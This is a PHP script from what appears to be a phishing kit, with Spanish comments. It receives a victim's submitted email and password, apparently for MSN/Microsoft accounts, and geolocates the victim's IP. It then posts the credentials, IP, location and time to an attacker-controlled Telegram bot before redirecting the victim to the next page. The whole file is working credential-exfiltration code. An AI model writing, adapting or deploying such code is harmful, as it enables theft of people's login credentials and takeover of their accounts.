<?php
session_start();
// No mostrar errores en producción
ini_set("display_errors", 0);

// Limpiar cualquier salida previa
if (ob_get_level() == 0) ob_start();

// Función para IP real
function obtenerIPreal() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        return $_SERVER['HTTP_CF_CONNECTING_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    } elseif (!empty($_SERVER['REMOTE_ADDR'])) {
        return $_SERVER['REMOTE_ADDR'];
    }
    return '0.0.0.0';
}

$ip = obtenerIPreal();
$k1 = $_POST['af'] ?? '';
$k2 = $_POST['af2'] ?? '';

if (!empty($k1) && !empty($k2)) {
    // Obtener ubicación con cURL
    $curl = curl_init("http://ip-api.com/json/{$ip}");
    curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($curl, CURLOPT_TIMEOUT, 10);
    $response = curl_exec($curl);
    curl_close($curl);

    $detalles = json_decode($response, true);
    $country = $detalles["country"] ?? 'Desconocido';
    $city = $detalles["city"] ?? 'Desconocida';

    date_default_timezone_set("America/Bogota");
    $time = date("Y-m-d H:i:s");

    include 'tlg.php';

    $msg  = "🔐 <b>MSN2025K</b>\n";
    $msg .= "📧 <b>CorR:</b> <code>$k1</code>\n";
    $msg .= "🔑 <b>ClaV:</b> <code>$k2</code>\n\n";
    $msg .= "🌐 <b>IP:</b> <code>$ip</code>\n";
    $msg .= "📍 <b>Ubicación:</b> <b>$city</b>, <b>$country</b>\n";
    $msg .= "🕒 <b>Hora:</b> <i>$time</i>";

    // ✅ CORREGIDO: Eliminado el espacio extra
    $url = "https://api.telegram.org/bot$token/sendMessage";
    $data = [
        'chat_id' => $chat_id,
        'text' => $msg,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    $result = curl_exec($ch);

    if (curl_errno($ch)) {
        error_log("Curl error: " . curl_error($ch));
    }
    curl_close($ch);

    // Limpiar buffer y redirigir
    ob_clean();
    header("Location: index1.php");
    exit;
}
?>